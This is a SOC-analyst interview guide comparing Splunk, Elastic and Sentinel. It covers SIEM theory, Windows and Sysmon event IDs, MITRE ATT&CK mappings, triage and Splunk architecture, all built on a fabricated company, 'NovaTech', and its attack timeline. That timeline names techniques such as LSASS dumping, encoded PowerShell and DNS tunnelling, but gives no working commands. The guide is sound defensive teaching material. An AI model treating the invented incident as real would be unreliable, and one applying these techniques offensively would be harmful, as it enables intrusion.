# SIEM for SOC Analysts: Splunk, Elastic and Microsoft Sentinel

*A hands-on interview guide built on one fabricated company dataset (NovaTech Solutions).*


<div style="page-break-before: always"></div>

# The SOC Analyst's SIEM Guide: Splunk, Elastic and Microsoft Sentinel Side by Side

> **For:** Freshers preparing for SOC Analyst (L1/L2) interviews in India
> **Covers:** Splunk (SPL), Elastic Stack (KQL, Lucene, ES|QL, EQL), Microsoft Sentinel (KQL / Kusto)
> **Method:** One concept per chapter, shown in all three SIEMs, on one shared fake company dataset
> **Data:** `CYBER/SIEM/data/` (fake but realistic Windows, Sysmon, Linux, web, firewall, DNS and cloud sign-in logs)

---

## How this guide is organised

Most SIEM courses teach one tool from start to finish. Then you learn the next tool and forget the first one. This guide works differently. **Each chapter takes one idea and shows it in Splunk, then Elastic, then Sentinel**, one after the other. Seeing the same idea three times, with only the syntax changing, is the fastest way to remember all three.

```
Chapter N: <one concept>
   ├── Splunk (SPL)
   ├── Elastic (Kibana KQL / Lucene / ES|QL / EQL)
   ├── Microsoft Sentinel (KQL)
   └── "Remember it" table that compares the three
```

Every query runs on the same fake company, **NovaTech Solutions Pvt. Ltd. (Bengaluru)**. The dataset holds one normal day followed by one day of attacks. Every result shown in the guide was produced from that data, so you can check your own output against it.

## Chapter map

| # | Chapter | What you get out of it |
|---|---------|------------------------|
| 1 | SOC and SIEM fundamentals | Every theory question: SOC tiers, the SIEM pipeline, correlation, MITRE ATT&CK, triage, TP/FP |
| 2 | Architecture of Splunk, Elastic and Sentinel | Components, data flow, storage, clustering, ports, licensing, compared side by side |
| 3 | Lab setup from scratch | Installing all three SIEMs (Docker plus free cloud options) |
| 4 | The NovaTech dataset | The company, its hosts and users, the attack story, every log format and field |
| 5 | Data onboarding | Indexes, sourcetypes, props/transforms, mappings, ingest pipelines, ECS, DCRs and tables, loading the data |
| 6 | Search basics | Filters, booleans, wildcards, comparisons, case sensitivity, time ranges |
| 7 | Selecting and shaping fields | table/fields/rename/eval/sort/dedup, project/extend, KEEP/EVAL |
| 8 | Aggregation and statistics | stats/summarize/STATS, top/rare, distinct counts, timecharts, percentiles |
| 9 | Strings, regex and parsing | rex/parse/GROK/DISSECT, conditions, multivalue fields, JSON, base64 |
| 10 | Time and sequences | Time functions, bucketing, streamstats/prev(), transactions/sessions, beaconing, EQL sequences |
| 11 | Lookups, joins and enrichment | lookup/inputlookup, join kinds, watchlists, ENRICH/LOOKUP JOIN, threat-intel matching |
| 12 | Visualisations and dashboards | Charts, dashboards, Lens, workbooks, `render` |
| 13 | Detection engineering and alerting | Alerts, correlation searches, detection rules, analytics rules, Sigma, tuning |
| 14 | Investigation playbooks | The full NovaTech incident worked end to end in all three SIEMs |
| 15 | Performance, administration and best practice | Fast searches, data models/tstats, shards, ILM, table plans, cost |
| 16 | Interview Q&A and cheat sheets | 150+ questions with answers, plus a one-page "Rosetta stone" for SPL, KQL and ES|QL |

## How to study it (a 3-week plan)

| Week | Days | What to do |
|------|------|------------|
| 1 | 1–2 | Chapters 1 and 2. Read them twice. Draw each architecture from memory. |
| 1 | 3–5 | Chapters 3–5. Install everything and load the data. Things will break. Fixing them is the lesson. |
| 2 | 6–10 | Chapters 6–11. Type **every** query yourself. Do not copy and paste. |
| 3 | 11–12 | Chapters 12–13. Build one dashboard and three detections in each SIEM. |
| 3 | 13–14 | Chapter 14. Investigate the incident without looking at the answers first. |
| 3 | 15+ | Chapters 15–16. Answer every interview question out loud. |

> **Tip:** Interviewers rarely want perfect syntax. They want to see that you **think like an analyst**: what you look for, why, what you do next, and how you would cut false positives. Each query in this guide comes with that reasoning.

## Conventions used

* `index=windows` code blocks are **SPL** (Splunk).
* `event.code : "4625"` blocks marked *Kibana KQL* are **Kibana Query Language**, the search bar in Elastic.
* `FROM novatech-* | ...` blocks are **ES|QL**, Elastic's piped language.
* `sequence by ...` blocks are **EQL**, Elastic's Event Query Language.
* `SecurityEvent | where ...` blocks are **KQL (Kusto Query Language)** for Sentinel.

> **Warning:** "KQL" means two different things. **Kibana KQL** (Kibana Query Language) is a simple filter language in Elastic. **Kusto KQL** (Kusto Query Language) is the full piped analytics language in Sentinel, Defender and Azure Data Explorer. Interviewers like to ask about this. In this guide, "KQL" on its own always means Kusto, and the Elastic one is always called "Kibana KQL".

* All timestamps in the data are **UTC**. India is UTC+05:30, so `09:12 UTC` = `14:42 IST`.
* Day 1 = **2026-03-10** (normal day), Day 2 = **2026-03-11** (attack day). You can regenerate the data with different dates (see Chapter 4).
* Set your time picker to **2026-03-10 00:00 → 2026-03-12 00:00 (UTC)**, or "All time", before running any query.

## The attack story in one picture

You will uncover all of this yourself in later chapters. It is listed here so you can see where the guide is going.

```
Day 1 (2026-03-10)
 21:40  Port scan of 203.0.113.20 from 198.51.100.150 (401 ports)
 22:05  RDP brute force on WIN-FS01 from 198.51.100.150 (60 failures, no success)

Day 2 (2026-03-11)
 02:10  SSH brute force on web-prod-01 from 198.51.100.77 (120 failures)
 02:24  ...SUCCESS as "deploy" → downloads x.sh from 192.0.2.50 → creates backdoor user "sysupdate"
 03:00  Password spray on Entra ID (Azure AD) from 198.51.100.200 (22 accounts)
 05:30  Nikto + sqlmap + path traversal on the website from 198.51.100.23 (/etc/passwd leaked)
 09:12  Anita opens Invoice_March_2026.docm → WINWORD spawns encoded PowerShell
 09:13  Implant svchost-upd.exe dropped, Run key persistence, beaconing to 192.0.2.50 every ~60s
 09:40  Discovery commands (whoami, net group "Domain Admins", nltest ...)
 09:48  Anita's cloud session used from Amsterdam (impossible travel)
 10:05  LSASS dumped with comsvcs.dll MiniDump
 10:30  PsExec to WIN-FS01 using stolen admin.it password
 10:42  New user helpdesk.temp added to "Domain Admins" on WIN-DC01
 10:50  Scheduled task persistence on WS-ANITA
 11:00  DNS tunnelling (300 long TXT queries to *.t.cloudsync-dns.net)
 11:20  1.72 GB uploaded to 192.0.2.80 (exfiltration)
 11:52  Security log cleared on WIN-FS01 (EventID 1102)
```

Let's begin.


<div style="page-break-before: always"></div>

# Chapter 1 — SOC and SIEM Fundamentals

This chapter covers the theory that comes up in almost every SOC interview, whichever tool the company uses. Read it until you can explain each heading in two or three sentences of your own.

---

## 1.1 What is a SOC?

A **Security Operations Center (SOC)** is the team, processes and tools that **monitor, detect, analyse and respond** to security incidents 24×7.

**People → Process → Technology.** Interviewers often want this triad.

| Element | Examples |
|---------|----------|
| People | L1 analysts, L2 incident responders, L3 threat hunters, detection engineers, SOC manager |
| Process | Playbooks/runbooks, escalation matrix, SLAs, shift handover, incident response plan |
| Technology | SIEM, SOAR, EDR/XDR, firewall, IDS/IPS, threat-intel platform, ticketing (ServiceNow/Jira) |

### SOC tiers

| Tier | Role | Typical work |
|------|------|-------------|
| **L1 – Triage analyst** | Watch the alert queue | Validate alerts, collect context, close false positives, escalate real ones, write tickets |
| **L2 – Incident responder** | Deep analysis | Scope the incident, correlate across sources, contain (isolate host, disable user), remediate |
| **L3 – Threat hunter / SME** | Proactive work | Hunt for unknown threats, malware analysis, forensics, build and tune detections |
| **SOC manager** | Operations | Metrics, staffing, reporting, process improvement |

**SOC models:** in-house, outsourced (MSSP), hybrid, and virtual SOC. Many Indian freshers start at an **MSSP**, where one SOC monitors many client companies. That is why multi-SIEM skills matter.

### SOC metrics you should know

| Metric | Meaning |
|--------|---------|
| **MTTD** (Mean Time To Detect) | Time from when the attack starts until the SOC notices it |
| **MTTA** (Mean Time To Acknowledge) | Time from alert firing until an analyst picks it up |
| **MTTR** (Mean Time To Respond/Resolve) | Time from detection until containment or resolution |
| **Dwell time** | How long the attacker was inside the network before being detected |
| **False-positive rate** | Share of alerts that turned out not to be malicious. Too high leads to **alert fatigue** |
| **SLA** | Agreed response time per severity (for example, P1 = 15 min, P2 = 1 h) |

---

## 1.2 What is a SIEM?

**SIEM (Security Information and Event Management)** collects logs from everywhere, makes them searchable in one place, and **correlates** them to produce alerts.

The name joins two older ideas:

* **SIM (Security Information Management):** long-term storage, reporting, compliance.
* **SEM (Security Event Management):** real-time monitoring, correlation, alerting.

### Core functions of a SIEM (memorise the flow)

```
 1. COLLECT      agents, syslog, APIs, cloud connectors
 2. PARSE        split raw text into fields (timestamp, src_ip, user ...)
 3. NORMALISE    map to a common schema (CIM / ECS / ASIM) so "src", "SourceIP", "source.ip" mean the same thing
 4. ENRICH       add GeoIP, asset owner, user department, threat-intel match
 5. STORE/INDEX  make it fast to search; apply retention (hot → cold → archive)
 6. CORRELATE    rules that link events: "10 failures then 1 success from same IP"
 7. ALERT        create an alert/incident with severity and entities
 8. VISUALISE    dashboards, reports
 9. INVESTIGATE  search, pivot, timeline, case management
10. RESPOND      (with SOAR) automated playbooks: block IP, disable user, isolate host
```

### Why do companies need a SIEM?

1. **Central visibility.** There are too many devices to log in to one by one.
2. **Correlation.** A single failed login means nothing. 500 failures followed by a success is an attack.
3. **Compliance.** Regulations require logs to be kept and reviewed: PCI-DSS, ISO 27001, HIPAA, SOX, RBI cyber security framework, SEBI CSCRF, and the CERT-In directions.
4. **Forensics.** You can rebuild exactly what happened, even months later.
5. **Faster response.** Lower MTTD and MTTR.

> **India-specific point (good to mention in interviews):** The **CERT-In Directions of April 2022** require organisations to report certain cyber incidents to CERT-In **within 6 hours** of noticing them. They also require ICT system logs to be **kept for a rolling 180 days within Indian jurisdiction**. The **Digital Personal Data Protection (DPDP) Act, 2023** adds breach-notification duties for personal data. A SIEM is the tool that makes both possible.

### SIEM vs related tools

| Tool | What it does | How it relates to a SIEM |
|------|-------------|--------------------------|
| **Log management** | Collects and stores logs, with basic search | A SIEM adds correlation, alerting and a security context |
| **SOAR** (Security Orchestration, Automation and Response) | Runs automated playbooks and case management | Acts on SIEM alerts. Examples: Splunk SOAR, Sentinel playbooks (Logic Apps), Elastic + Tines/Shuffle |
| **EDR** (Endpoint Detection and Response) | Deep visibility and response on endpoints | Sends alerts and telemetry into the SIEM. Examples: Defender for Endpoint, CrowdStrike, Elastic Defend |
| **XDR** (Extended Detection and Response) | Vendor-integrated detection across endpoint, email, identity and cloud | Overlaps with SIEM. A SIEM is vendor-neutral and holds any log |
| **NDR** (Network Detection and Response) | Analyses network traffic | Another source feeding the SIEM |
| **UEBA** (User and Entity Behaviour Analytics) | Baselines normal behaviour and flags anomalies | Built into modern SIEMs (Splunk UBA, Sentinel UEBA, Elastic ML) |
| **TIP** (Threat Intelligence Platform) | Manages IOCs and feeds | Feeds IOCs into the SIEM for matching (MISP, OpenCTI) |
| **IDS/IPS** | Detects or blocks malicious network traffic using signatures | A log source for the SIEM (Snort, Suricata) |

---

## 1.3 Log sources: what to collect and why

A SIEM is only as good as the data in it. Know the **top log sources** and **why** each one matters.

| Source | Example product | Answers the question |
|--------|----------------|----------------------|
| Windows Security log | DC, servers, workstations | Who logged in, from where, what was created/changed |
| Sysmon | Microsoft Sysinternals | Which process ran, with what command line, what it connected to |
| Linux auth/syslog | `/var/log/auth.log`, `/var/log/secure` | SSH logins, sudo use, user creation |
| Web server | nginx, Apache, IIS | Who requested which URL; web attacks |
| Firewall | Palo Alto, Fortinet, Check Point | What talked to what, allowed or blocked, bytes moved |
| DNS | Windows DNS, Infoblox, Zeek | Which domains hosts looked up (C2, DGA, tunnelling) |
| Proxy | Zscaler, Squid, Bluecoat | Which websites users visited |
| Email gateway | M365 Defender, Proofpoint | Phishing delivery |
| Identity / cloud | Entra ID sign-ins, AWS CloudTrail | Cloud logins, impossible travel, MFA abuse |
| EDR | Defender, CrowdStrike | Malware detections, process trees |

### Must-know Windows Security Event IDs

| EventID | Meaning | Why the SOC cares |
|---------|---------|-------------------|
| **4624** | Successful logon | Baseline, lateral movement (type 3/10) |
| **4625** | Failed logon | Brute force, password spray |
| **4634 / 4647** | Logoff | Session length |
| **4648** | Logon with explicit credentials | `runas`, PsExec with `-u`, credential misuse |
| **4672** | Special privileges assigned | Admin logon |
| **4688** | Process created (needs command-line auditing turned on) | Malicious commands |
| **4697 / 7045** | Service installed (Security / System log) | PsExec, persistence |
| **4698** | Scheduled task created | Persistence |
| **4720** | User account created | Backdoor accounts |
| **4722 / 4725 / 4726** | User enabled / disabled / deleted | Account changes |
| **4728 / 4732 / 4756** | Member added to global / local / universal security group | Privilege escalation (for example, into Domain Admins) |
| **4740** | Account locked out | Brute force |
| **4768 / 4769 / 4771** | Kerberos TGT request / service ticket / pre-auth failed | Kerberoasting, AS-REP roasting, password spray |
| **4776** | NTLM credential validation | NTLM brute force |
| **1102** | Security audit log cleared | Covering tracks (always suspicious) |
| **4104** | PowerShell script block logging (PowerShell/Operational log) | Malicious PowerShell content |

### Logon types (4624/4625 `LogonType`)

| Type | Name | Example |
|------|------|---------|
| 2 | Interactive | Typing a password at the console |
| 3 | Network | Access to a file share, PsExec, most remote tools |
| 4 | Batch | Scheduled task |
| 5 | Service | A service started under an account |
| 7 | Unlock | Unlocking the screen |
| 8 | NetworkCleartext | IIS basic auth, PowerShell with CredSSP |
| 9 | NewCredentials | `runas /netonly` |
| 10 | RemoteInteractive | RDP |
| 11 | CachedInteractive | Laptop logon without access to the DC |

### 4625 failure codes (`Status` / `SubStatus`)

| Code | Meaning | What it suggests |
|------|---------|-----------------|
| `0xC0000064` | User name does not exist | Attacker guessing user names |
| `0xC000006A` | Correct user name, wrong password | Brute force against a real account |
| `0xC0000234` | Account locked out | Brute force has reached the lockout threshold |
| `0xC0000072` | Account disabled | Someone trying an old account |
| `0xC000006F` | Logon outside allowed hours | |
| `0xC0000071` | Password expired | |

### Must-know Sysmon Event IDs

| ID | Meaning | | ID | Meaning |
|----|---------|-|----|---------|
| 1 | Process creation (with hashes and command line) | | 11 | File created |
| 3 | Network connection | | 12/13/14 | Registry create/set/rename |
| 5 | Process terminated | | 15 | File stream created (ADS, Mark-of-the-Web) |
| 7 | Image (DLL) loaded | | 17/18 | Named pipe created/connected |
| 8 | CreateRemoteThread (injection) | | 22 | DNS query |
| 10 | Process access (for example, LSASS access = credential theft) | | 23/26 | File delete (archived/detected) |

### Linux log locations

| File | Distro | Contains |
|------|--------|----------|
| `/var/log/auth.log` | Debian/Ubuntu | SSH, sudo, su, useradd |
| `/var/log/secure` | RHEL/CentOS/Rocky | Same, on Red Hat systems |
| `/var/log/syslog` / `/var/log/messages` | Ubuntu / RHEL | General system messages |
| `/var/log/audit/audit.log` | All (auditd) | Detailed syscall auditing (execve, file access) |
| `journalctl` | systemd | Binary journal (all services) |

---

## 1.4 How logs reach a SIEM

| Method | How it works | Example |
|--------|-------------|---------|
| **Agent** | Software on the host reads logs and sends them | Splunk Universal Forwarder, Elastic Agent, Azure Monitor Agent |
| **Agentless / Syslog** | The device sends logs over UDP/TCP 514 (TLS 6514) to a collector | Firewalls, switches, Linux rsyslog |
| **API pull** | The SIEM calls a cloud API on a schedule | M365, AWS CloudTrail, Okta |
| **Push / HTTP** | The source POSTs JSON to the SIEM | Splunk HEC, Sentinel Logs Ingestion API |
| **Windows Event Forwarding (WEF)** | Windows built-in forwarding to a collector server | Many hosts → WEC server → SIEM agent |

### Common log formats

| Format | Example | Notes |
|--------|---------|-------|
| **Syslog (RFC 3164)** | `Mar 11 02:24:51 web-prod-01 sshd[4388]: Accepted ...` | Old BSD style. **No year and no time zone**, a classic parsing problem |
| **Syslog (RFC 5424)** | `<34>1 2026-03-11T02:24:51Z web-prod-01 sshd 4388 - - Accepted ...` | Has ISO time, year and structured data |
| **CEF** (Common Event Format, ArcSight) | `CEF:0|Vendor|Product|1.0|100|name|5|src=1.2.3.4 dst=...` | Pipe header plus key=value. Sentinel puts it in `CommonSecurityLog` |
| **LEEF** (IBM QRadar) | `LEEF:2.0|Vendor|Product|...` | Similar to CEF |
| **JSON** | `{"EventID":4625,...}` | Easy to parse, self-describing |
| **Key=value** | `action=deny src_ip=...` | Most SIEMs extract it automatically |
| **CSV / W3C** | IIS, DNS exports | Fields defined by a header row |
| **XML** | Native Windows EVTX | Verbose. Usually converted to JSON |

### Sizing terms

* **EPS (Events Per Second):** used to size a SIEM. A small company might produce 500 EPS, a bank more than 50,000 EPS.
* **GB/day:** most licences are priced on ingest volume (Splunk ingest licence, Sentinel per-GB).
* Rough rule of thumb: average Windows event ≈ 500 bytes–1 KB, so 1,000 EPS ≈ 40–85 GB/day.

---

## 1.5 Parsing, normalisation and schemas

**Parsing** splits raw text into named fields. **Normalisation** makes different vendors use the **same field names** and values. Then one detection rule works for all of them.

```
Palo Alto:   src=10.1.1.5        Fortinet: srcip=10.1.1.5     Windows: IpAddress=10.1.1.5
                     \                   |                     /
                      ───────────►  one common name  ◄────────
Splunk CIM: src      Elastic ECS: source.ip      Sentinel ASIM: SrcIpAddr
```

| SIEM | Schema | Example fields |
|------|--------|---------------|
| Splunk | **CIM (Common Information Model)** plus data models (Authentication, Network_Traffic, Endpoint, Web ...) | `src`, `dest`, `user`, `action`, `app` |
| Elastic | **ECS (Elastic Common Schema)**, now being merged with OpenTelemetry semantic conventions | `source.ip`, `destination.port`, `user.name`, `event.outcome`, `process.command_line` |
| Sentinel | **ASIM (Advanced Security Information Model)** parsers | `SrcIpAddr`, `TargetUsername`, `EventResult`, `ActingProcessCommandLine` |
| Vendor-neutral | **OCSF (Open Cybersecurity Schema Framework)** | Used by AWS Security Lake, Splunk and others |

**Schema-on-write vs schema-on-read (very common interview question)**

| | Schema-on-write | Schema-on-read |
|-|-----------------|----------------|
| When fields are created | At ingest time, before storage | At search time, while querying |
| Example | Elastic (mapping + ingest pipeline); Sentinel tables (DCR transformations) | Splunk (mostly search-time extraction); KQL `parse` on `RawData` |
| Upside | Fast queries, consistent fields | Flexible. You can re-parse old data with a new regex |
| Downside | Bad parsing = bad data forever (re-index needed) | Slower queries, extraction repeated on every search |

> Splunk is "mostly" schema-on-read: `_time`, `host`, `source`, `sourcetype` and `INDEXED_EXTRACTIONS` are written at index time, everything else is extracted at search time.

---

## 1.6 Correlation and detection types

| Type | Idea | NovaTech example |
|------|------|-----------------|
| **Single-event / signature** | One event is bad by itself | EventID 1102 (log cleared) |
| **Threshold** | Count > N in time T | > 20 failed SSH logins from one IP in 10 min |
| **Sequence / multi-stage** | A then B (in order, within a time window) | Many failures **then** a success from the same IP |
| **Aggregation / distinct count** | Many distinct values | One IP tries 20 different user names (password spray) |
| **Statistical / anomaly** | Different from the baseline | Anita uploads 1.7 GB when her usual is 2 MB |
| **Indicator match (IOC)** | Event field matches a threat-intel list | Connection to `192.0.2.50` (known C2) |
| **Behavioural / UEBA / ML** | Learned per-user or per-entity behaviour | First-time country for a user (impossible travel) |
| **New term / first seen** | A value never seen before | First time `rundll32.exe` was run by Anita |
| **Risk-based alerting (RBA)** | Add risk scores per entity and alert when the total is high | Splunk ES risk index, Elastic entity risk score, Sentinel UEBA |

### Alert outcomes (definitely asked)

| Outcome | Meaning |
|---------|---------|
| **True Positive (TP)** | Alert fired and it **was** malicious |
| **False Positive (FP)** | Alert fired but it was **not** malicious (bad rule or benign activity) |
| **True Negative (TN)** | No alert and nothing bad happened |
| **False Negative (FN)** | **No alert but it WAS malicious.** This is the most dangerous case |
| **Benign Positive / Benign True Positive (BTP)** | The rule worked correctly, but the activity was authorised (for example, a pen test or an admin script). Sentinel has this closing classification |

**Tuning** means reducing FPs without creating FNs: add exclusions (allow-lists), raise thresholds, add context (asset criticality), or join with other data.

---

## 1.7 Frameworks

### MITRE ATT&CK

A public knowledge base of **adversary Tactics, Techniques and Procedures (TTPs)** based on real-world observations.

* **Tactic** = the attacker's **why** (goal). There are 14 in Enterprise ATT&CK: Reconnaissance, Resource Development, Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command and Control, Exfiltration, Impact.
* **Technique** = the **how** (for example, T1110 Brute Force). **Sub-technique** = more specific (T1110.003 Password Spraying).
* **Procedure** = the exact way a specific group carried it out.

**NovaTech attack mapped to ATT&CK** (you will use these in your detections):

| Activity | Tactic | Technique |
|---------|--------|-----------|
| SSH brute force | Credential Access | T1110.001 Password Guessing |
| Entra ID password spray | Credential Access | T1110.003 Password Spraying |
| Website exploited, SQLi | Initial Access | T1190 Exploit Public-Facing Application |
| Malicious Word document | Initial Access / Execution | T1566.001 Spearphishing Attachment, T1204.002 Malicious File |
| Encoded PowerShell | Execution | T1059.001 PowerShell (+ T1027 Obfuscated Files) |
| Run key / scheduled task | Persistence | T1547.001 Registry Run Keys, T1053.005 Scheduled Task |
| whoami / net group / nltest | Discovery | T1033, T1069.002, T1482 |
| LSASS dump via comsvcs.dll | Credential Access | T1003.001 LSASS Memory |
| PsExec with stolen creds | Lateral Movement | T1021.002 SMB/Admin Shares, T1569.002 Service Execution |
| New user + Domain Admins | Persistence / Priv-Esc | T1136.002 Domain Account, T1098 Account Manipulation |
| Beaconing over HTTPS | Command and Control | T1071.001 Web Protocols |
| DNS tunnelling | C2 / Exfiltration | T1071.004 DNS, T1048 |
| Large upload | Exfiltration | T1041 Exfiltration over C2 / T1567 |
| Log cleared | Defense Evasion | T1070.001 Clear Windows Event Logs |
| Cloud session from another country | Initial Access | T1078.004 Valid Accounts: Cloud Accounts |

### Cyber Kill Chain (Lockheed Martin)

Recon → Weaponization → Delivery → Exploitation → Installation → Command and Control → Actions on Objectives. It is a simpler, linear model. ATT&CK is more detailed and is a matrix rather than a line.

### Pyramid of Pain (David Bianco)

From easiest for the attacker to change (bottom) to hardest (top):

```
            /  TTPs  \           ← hardest for the attacker to change: detect behaviour
           /  Tools    \
          / Network/Host \
         /   Artifacts    \
        /  Domain Names    \
       /   IP Addresses     \
      /   Hash Values        \   ← trivial to change
```

This is why behaviour-based detections (for example, "Office app spawns PowerShell") beat IOC-only detections.

### IOC vs IOA

* **IOC (Indicator of Compromise):** evidence that something bad *already happened*. Examples: a hash, an IP, a domain.
* **IOA (Indicator of Attack):** behaviour that shows an attack *in progress*. Example: Word spawning PowerShell with `-enc`.

### Incident response lifecycle

* **NIST SP 800-61:** (1) Preparation → (2) Detection & Analysis → (3) Containment, Eradication & Recovery → (4) Post-Incident Activity. Revision 3 (2025) reorganises this around the NIST CSF 2.0 functions (Govern, Identify, Protect, Detect, Respond, Recover). Knowing the four classic phases is still expected.
* **SANS PICERL:** Preparation, Identification, Containment, Eradication, Recovery, Lessons learned.

---

## 1.8 The L1 triage workflow (say this in interviews)

When an alert fires:

```
1. READ the alert       What rule? What entities (user, host, IP)? Severity? Time?
2. VALIDATE             Open the raw events. Is the logic correct? Is it a known FP pattern?
3. ENRICH / CONTEXT     IP reputation (VirusTotal, AbuseIPDB), asset criticality, user role,
                        GeoIP, is it a pen-test window? Has this happened before?
4. SCOPE                Same IOC on other hosts? Other users? Before/after events (timeline)?
5. DECIDE               FP → close with a reason (and suggest tuning)
                        TP → severity, escalate to L2 with evidence, start containment per playbook
6. DOCUMENT             Ticket notes: what, when, who, evidence (queries + screenshots), actions taken
```

A good one-line ticket summary looks like this:
> "At 02:24:51 UTC, `deploy` successfully logged in to web-prod-01 via SSH password auth from 198.51.100.77 after 120 failed attempts from the same IP (14 min). Post-login sudo activity downloaded a script from 192.0.2.50 and created user `sysupdate` with sudo rights. Escalated to L2 as P1. Recommend isolating web-prod-01, disabling `deploy` and `sysupdate`, and blocking 198.51.100.77 and 192.0.2.50."

---

## 1.9 Quick self-check

1. What are the 10 functions of a SIEM, in order?
2. Explain schema-on-read vs schema-on-write, with one SIEM example of each.
3. Which Event ID would show PsExec on the target host? (Hint: 7045/4697, plus 4624 type 3.)
4. What is the difference between `0xC0000064` and `0xC000006A`?
5. Why is a False Negative worse than a False Positive?
6. What is the difference between Kibana KQL and Kusto KQL?
7. What do CERT-In's 2022 directions require about incident reporting and log retention?


<div style="page-break-before: always"></div>

# Chapter 2 — Architecture: How Each SIEM Works Inside

Interviewers love "draw the architecture" and "what happens to a log from source to search". This chapter covers each SIEM in the same order:

1. Big picture
2. Components
3. Data path (how one event flows)
4. Storage and retention
5. Scaling and high availability
6. Ports, licensing and versions

The chapter ends with a **concept-mapping table** that links the three, so each one helps you remember the others.

---

## 2.1 Splunk

### Big picture

```
 DATA SOURCES                COLLECTION              INDEXING TIER            SEARCH TIER
 ─────────────               ──────────              ─────────────            ───────────
 Windows / Linux  ──►  Universal Forwarder ─┐
 Network devices  ──►  Syslog server + UF  ─┼──9997──► Indexer 1 ◄──┐       Search Head(s)
 Cloud APIs       ──►  Heavy Forwarder     ─┤         Indexer 2     ├─────►  (Splunk Web :8000)
 Apps (HTTP)      ──►  HEC :8088 ──────────┘         Indexer 3 ◄──┘        users run SPL here
                                                         ▲
             Deployment Server (manages forwarder configs)  Cluster Manager (manages indexer cluster)
             License Manager            Monitoring Console          Deployer (manages SH cluster)
```

### Components

| Component | What it does | Key points |
|-----------|-------------|-----------|
| **Universal Forwarder (UF)** | Light agent that **collects and sends** data | Does not parse (except structured data with `INDEXED_EXTRACTIONS`). Small footprint. No web UI. The most common component |
| **Heavy Forwarder (HF)** | Full Splunk instance that **parses, filters, routes and masks** data before sending | Used for API add-ons (for example, pulling cloud logs), dropping noisy events, routing to different indexers |
| **Indexer** | **Parses** and **stores** data in indexes, and **searches** its own data | Does the heavy lifting. Holds buckets |
| **Search Head (SH)** | UI and search coordinator | Sends the search to indexers, merges results (map-reduce), stores knowledge objects (saved searches, dashboards, lookups) |
| **Deployment Server (DS)** | Pushes apps/configs to forwarders | Forwarders "phone home". Groups are called **server classes** |
| **Cluster Manager** (formerly Cluster Master) | Manages an **indexer cluster** | Enforces replication/search factor, pushes indexer configs (configuration bundle) |
| **Deployer** | Pushes apps to a **search head cluster** | Separate from the deployment server |
| **License Manager** (formerly License Master) | Tracks daily ingest against the licence | |
| **Monitoring Console** | Health dashboards for the deployment | |
| **HTTP Event Collector (HEC)** | Token-based HTTP/JSON input on port 8088 | Used by apps, containers and cloud functions |

> **Interview trap:** "Does the Universal Forwarder parse data?" Answer: **No.** The UF only does **input** (it breaks data into 64 KB blocks and adds metadata such as host, source, sourcetype and index). Parsing happens on the **indexer or heavy forwarder**. The exception is structured data (`INDEXED_EXTRACTIONS` for CSV/JSON/W3C), which the UF *does* parse.

### Data path: the Splunk data pipeline

```
INPUT  ──►  PARSING  ──►  INDEXING  ──►  SEARCH
(UF/HF)     (HF or Indexer)  (Indexer)    (SH + indexers)

INPUT     : read file / port / script / HEC; tag host, source, sourcetype, index
PARSING   : 1) line breaking  (LINE_BREAKER, SHOULD_LINEMERGE)
            2) timestamp      (TIME_PREFIX, TIME_FORMAT, TZ, MAX_TIMESTAMP_LOOKAHEAD)
            3) annotate & transform: index-time field extraction, host/sourcetype override,
               masking with SEDCMD, routing/filtering to nullQueue (TRANSFORMS-)
INDEXING  : write compressed raw data + build tsidx (time-series index); licence is counted here
SEARCH    : search-time field extraction (EXTRACT/REPORT/KV_MODE), aliases, calculated fields,
            lookups, event types, tags → then your SPL commands
```

Internally the pipeline uses **queues**: parsing queue → aggregation queue (line merging, timestamps) → typing queue (regex replacement, annotation) → index queue. "Blocked queues" in `splunkd.log` are a classic performance problem.

The two files that control parsing:

* **`props.conf`**: settings per sourcetype, source or host (line breaking, timestamps, `KV_MODE`, `EXTRACT-`, `TRANSFORMS-`, `REPORT-`, `SEDCMD-`).
* **`transforms.conf`**: the regex rules that `props.conf` points to (field extraction, routing, host override, lookups).

You will write both in Chapter 5.

### Default fields on every event

| Field | Meaning |
|-------|---------|
| `_time` | Event timestamp (epoch) |
| `_raw` | The original event text |
| `host` | Where the event came from |
| `source` | File path / port / input (for example, `/var/log/auth.log`) |
| `sourcetype` | Format of the data (for example, `linux_secure`), **controls how it is parsed** |
| `index` | Where it is stored |
| `splunk_server` | Which indexer returned it |
| `linecount`, `punct`, `date_hour`, `date_wday` ... | Extra default fields |

### Storage: indexes and buckets

An **index** is a directory of **buckets**. Each bucket holds events for a time range.

| Bucket state | Writable? | Searchable? | Where | Notes |
|-------------|-----------|-------------|-------|-------|
| **Hot** | Yes | Yes | `homePath` (fast disk) | Newest data, currently being written |
| **Warm** | No | Yes | `homePath` | Rolled from hot (size/time/restart) |
| **Cold** | No | Yes | `coldPath` (cheaper disk) | Older data |
| **Frozen** | — | **No** | Deleted by default, or archived to `coldToFrozenDir` | Reached the retention limit |
| **Thawed** | No | Yes | `thawedPath` | Frozen data restored manually |

Inside a bucket:

* `rawdata/journal.zst` (or `.gz`): compressed raw events (typically about 15% of the original size)
* `*.tsidx`: **time-series index files**, an inverted index of terms → event locations (about 35% of the original)
* Bloom filters, plus `.data` metadata files (hosts/sources/sourcetypes)

Rule of thumb: **disk ≈ 50% of raw ingest** (15% raw + 35% index) per copy.

Key `indexes.conf` settings: `homePath`, `coldPath`, `thawedPath`, `maxTotalDataSizeMB`, `frozenTimePeriodInSecs` (retention, default about 6 years), `maxHotBuckets`, `maxDataSize`, `coldToFrozenDir`.

Built-in indexes: `main` (default), `_internal` (Splunk's own logs), `_audit` (user and search activity), `_introspection` (performance), `summary` (summary indexing).

### How a search runs (map-reduce)

1. You run SPL on the **search head**.
2. The SH splits the search. **Streaming** commands (`search`, `where`, `eval`, `rex`, `fields`) run **on the indexers in parallel** (the map phase).
3. Indexers use **tsidx + bloom filters + time range** to open only the buckets that matter.
4. **Transforming** commands (`stats`, `chart`, `timechart`, `top`) do a pre-aggregation on the indexers, then a final merge on the SH (the reduce phase).

| Command type | Examples | Runs on |
|-------------|----------|---------|
| Generating | `search` (implicit), `tstats`, `inputlookup`, `makeresults`, `rest` | Start of a search |
| Distributable streaming | `eval`, `where`, `rex`, `fields`, `rename`, `lookup` (non-local) | Indexers |
| Centralized streaming | `head`, `streamstats`, `transaction` (mostly), `dedup` (partly) | Search head |
| Transforming | `stats`, `chart`, `timechart`, `top`, `rare` | Indexers (partial) + SH (final) |
| Dataset processing | `sort`, `eventstats`, `join` | Search head |

